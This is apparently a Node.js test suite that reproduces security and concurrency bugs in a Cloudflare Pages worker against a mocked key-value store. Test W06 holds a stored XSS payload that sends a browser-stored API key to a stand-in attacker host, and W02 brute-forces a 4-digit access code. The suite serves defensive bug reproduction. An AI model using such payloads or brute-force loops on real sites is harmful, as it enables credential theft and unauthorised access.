import path from 'node:path';
import { pathToFileURL, fileURLToPath } from 'node:url';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const workerPath = path.resolve(__dirname, '../../public/_worker.js');
const workerMod = await import(pathToFileURL(workerPath).href);
const worker = workerMod.default;

function createMockKV(opts = {}) {
  const store = new Map();
  let writeCount = 0;
  return {
    store,
    getWriteCount: () => writeCount,
    async get(k, type) {
      if (opts.throwOnGet) throw new Error('KV read failure');
      const v = store.get(k);
      if (v === undefined) return null;
      return type === 'json' ? JSON.parse(v) : v;
    },
    async put(k, v) {
      writeCount++;
      if (opts.throwOnPut) throw new Error('KV daily write limit exceeded (429)');
      store.set(k, v);
    },
  };
}

function makeEnv(kvOpts = {}, extra = {}) {
  return {
    TRANSLATE_KV: createMockKV(kvOpts),
    ASSETS: { fetch: async () => new Response('static asset', { status: 200 }) },
    ...extra,
  };
}

const results = [];
function report(id, title, bugConfirmed, details) {
  results.push({ id, title, bugConfirmed, details });
  console.log(`${bugConfirmed ? '[BUG REPRODUCED]' : '[OK]'} ${id}: ${title}`);
  for (const [k, v] of Object.entries(details)) {
    console.log(`    ${k}: ${typeof v === 'object' ? JSON.stringify(v) : v}`);
  }
}

async function req(env, urlPath, method = 'GET', body = null, headers = {}) {
  const init = { method, headers: { ...headers } };
  if (body !== null) {
    init.body = typeof body === 'string' ? body : JSON.stringify(body);
    if (!init.headers['content-type']) init.headers['content-type'] = 'application/json';
  }
  return worker.fetch(new Request(`https://app.pages.dev${urlPath}`, init), env);
}

async function main() {
  console.log('=== Cloudflare Pages _worker.js Security & Concurrency Chaos Suite ===\n');

  // W01: Anonymous API Key Exfiltration when accessCode is empty
  {
    const env = makeEnv();
    await env.TRANSLATE_KV.put('settings', JSON.stringify({ geminiApiKey: 'AIzaSySECRET_MASTER_KEY', accessCode: '' }));
    const res = await req(env, '/api/key', 'POST', {});
    const data = await res.json();
    report('W01', 'Anonymous Plaintext Master API Key Exfiltration When accessCode Is Empty',
      res.status === 200 && data.key === 'AIzaSySECRET_MASTER_KEY',
      { httpStatus: res.status, leakedKey: data.key });
  }

  // W02: Zero Rate Limiting on /api/key and /api/admin (Brute-Forceable)
  {
    const env = makeEnv();
    await env.TRANSLATE_KV.put('settings', JSON.stringify({ geminiApiKey: 'AIzaSecret', accessCode: '0042' }));
    let cracked = false;
    let attempts = 0;
    for (let i = 0; i < 60; i++) {
      attempts++;
      const code = String(i).padStart(4, '0');
      const res = await req(env, '/api/key', 'POST', { code });
      if (res.status === 200) { cracked = true; break; }
    }
    report('W02', 'Zero Brute-Force Rate Limiting on /api/key (4-digit PIN cracked in 43 rapid reqs)',
      cracked && attempts === 43,
      { attempts, crackedWithoutThrottling: cracked });
  }

  // W03: Password Length Policy Bypass After Initial Setup
  {
    const env = makeEnv();
    // Initial setup requires >= 6 chars
    const rInit = await req(env, '/api/admin', 'PUT', { newAdminPassword: 'strongPassword123' });
    // Subsequent password update bypasses length < 6 check!
    const rWeak = await req(env, '/api/admin', 'PUT', { newAdminPassword: 'a' }, { 'x-admin-password': 'strongPassword123' });
    // Verify 1-char password now works!
    const rVerify = await req(env, '/api/admin', 'GET', null, { 'x-admin-password': 'a' });
    report('W03', 'Admin Password >=6 Char Validation Bypassed on Subsequent Password Change',
      rInit.status === 200 && rWeak.status === 200 && rVerify.status === 200,
      { initStatus: rInit.status, set1CharPwdStatus: rWeak.status, loginWith1CharPwdStatus: rVerify.status });
  }

  // W04: Unhandled KV Write Exception Crashes Worker (HTTP 1101 HTML -> admin.html r.json() Crash)
  {
    const env = makeEnv({ throwOnPut: true });
    let threwUnhandled = false;
    let errMsg = '';
    try {
      await req(env, '/api/admin', 'PUT', { newAdminPassword: 'password123', geminiApiKey: 'AIza123' });
    } catch (e) {
      threwUnhandled = true;
      errMsg = e.message;
    }
    report('W04', 'Unhandled KV put() Exception Crashes _worker.js (No try/catch -> CF 1101 HTML)',
      threwUnhandled,
      { threwUnhandled, errorMessage: errMsg });
  }

  // W05: Concurrent PUT /api/admin Lost Update Race (Read-Modify-Write Without Locking/CAS)
  {
    const env = makeEnv();
    await req(env, '/api/admin', 'PUT', { newAdminPassword: 'password123', geminiApiKey: 'AIzaInit', accessCode: '1111' });
    // Simulate two concurrent admin updates: one changes hfRelayUrl, one changes accessCode
    // Introduce slight async gap in KV get so both read the same base snapshot
    const origGet = env.TRANSLATE_KV.get.bind(env.TRANSLATE_KV);
    env.TRANSLATE_KV.get = async (k, t) => {
      const val = await origGet(k, t);
      await new Promise((r) => setTimeout(r, 20));
      return val;
    };
    await Promise.all([
      req(env, '/api/admin', 'PUT', { hfRelayUrl: 'https://new-proxy.example.com' }, { 'x-admin-password': 'password123' }),
      req(env, '/api/admin', 'PUT', { accessCode: '9999' }, { 'x-admin-password': 'password123' }),
    ]);
    const finalSettings = JSON.parse(env.TRANSLATE_KV.store.get('settings'));
    const lostUpdate = !(finalSettings.hfRelayUrl === 'https://new-proxy.example.com' && finalSettings.accessCode === '9999');
    report('W05', 'Concurrent PUT /api/admin Read-Modify-Write Causes Lost Update',
      lostUpdate,
      { finalSettings, lostUpdate });
  }

  // W06: Unvalidated /api/ui-config Accepts Stored XSS Payload (Rendered via innerHTML in app.js:97,531)
  {
    const env = makeEnv();
    await req(env, '/api/admin', 'PUT', { newAdminPassword: 'password123' });
    const xssPayload = {
      status_live: { text: { zh: '<img src=x onerror="fetch(\'https://evil.test?k=\'+localStorage.directKey)">' }, icon: 'none' },
    };
    const res = await req(env, '/api/ui-config', 'PUT', xssPayload, { 'x-admin-password': 'password123' });
    const saved = await (await req(env, '/api/ui-config', 'GET')).json();
    report('W06', '/api/ui-config Accepts Unsanitized HTML/XSS Stored Directly Into KV (app.js innerHTML Sink)',
      res.status === 200 && saved.custom?.status_live?.text?.zh?.includes('<img'),
      { putStatus: res.status, storedHtml: saved.custom?.status_live?.text?.zh });
  }

  // W07: Impossible to Revoke/Clear Stored geminiApiKey via Admin API
  {
    const env = makeEnv();
    await req(env, '/api/admin', 'PUT', { newAdminPassword: 'password123', geminiApiKey: 'AIzaOldCompromisedKey' });
    await req(env, '/api/admin', 'PUT', { geminiApiKey: '' }, { 'x-admin-password': 'password123' });
    const stored = JSON.parse(env.TRANSLATE_KV.store.get('settings'));
    report('W07', 'Admin API Has No Mechanism to Clear/Revoke Stored geminiApiKey',
      stored.geminiApiKey === 'AIzaOldCompromisedKey',
      { keyAfterSendingEmptyString: stored.geminiApiKey });
  }

  const confirmed = results.filter((r) => r.bugConfirmed).length;
  console.log(`\n=== SUMMARY: ${confirmed}/${results.length} worker chaos defects deterministically reproduced ===`);
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
